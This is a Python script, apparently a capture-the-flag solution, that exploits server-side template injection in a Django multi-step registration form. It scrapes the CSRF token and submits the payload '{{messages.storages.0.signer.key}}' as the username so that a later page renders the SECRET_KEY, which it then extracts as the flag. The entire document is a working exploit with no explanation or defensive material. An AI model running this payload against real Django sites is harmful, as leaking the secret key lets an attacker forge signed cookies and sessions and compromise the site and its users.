# Django SSTI: the step1 name is pasted into the step3 template; the messages cookie signer holds SECRET_KEY (the flag)
import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
def post(path, data):
    page = op.open(base + path).read().decode()
    tok = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    data['csrfmiddlewaretoken'] = tok
    req = urllib.request.Request(base + path, urllib.parse.urlencode(data).encode(), headers={'Referer': base + path})
    return op.open(req).read().decode()
post('/accounts/register/step1/', {'name': '{{messages.storages.0.signer.key}}', 'password': 'phantompass123'})
post('/accounts/register/step2/', {'email': 'p@example.com'})
body = op.open(base + '/accounts/register/step3/').read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[-400:])
print(m.group(0))
